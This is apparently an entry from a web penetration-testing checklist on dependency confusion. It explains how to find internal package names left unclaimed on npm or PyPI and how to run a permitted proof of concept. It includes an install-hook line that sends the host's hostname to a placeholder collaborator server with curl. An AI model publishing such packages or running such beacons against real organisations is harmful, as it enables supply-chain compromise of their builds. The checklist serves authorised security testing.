<!-- status: done -->
## WEB-TEC-21 · Dependency confusion {#web-tec-21}

> <span class="tag">`[AdvWebPentestChecklist]`</span> · **Found via** [recon fingerprint](#web-mth-04) · **Checks** 2

> ⚠ **Lab / authorised use only — can modify data, run code, bypass auth, or disrupt service.** Benign proof only; never run in production.

**Product focus.** Tech · internal package names resolvable from public registries. Benign proof only, program-permitting.

#### 🔴 **P1** Internal package name disclosure
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** You see internal package names (package.json, requirements, build logs).

1. Collect internal/private package names from JS bundles, lockfiles, errors, CI logs.
2. Check whether each name is unregistered on the public registry (npm/PyPI).
3. An unclaimed internal name is the vulnerability.

~~~~text
PAYLOAD: npm view <internal-pkg>  → 404   |   pip index versions <pkg>
~~~~

**Confirm:** An internal package name is unclaimed on the public registry.  
**Escalate:** Dependency-confusion supply-chain risk.

#### 🟠 **P2** Benign PoC (only if allowed)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** The program permits a PoC.

1. Publish a harmless package under the name with a benign callback (DNS/HTTP beacon only).
2. No data collection beyond a hostname/timestamp; no code that acts on the host.
3. Confirm a build pulls your package, then report.

~~~~text
PAYLOAD: package postinstall → curl YOUR-COLLAB/$(hostname)  (benign beacon only)
~~~~

**Confirm:** A build resolves your package (callback fires).  
**Escalate:** Supply-chain RCE potential; keep PoC benign.  
**Note:** Only publish if the program explicitly allows it; benign callback only, never data theft.
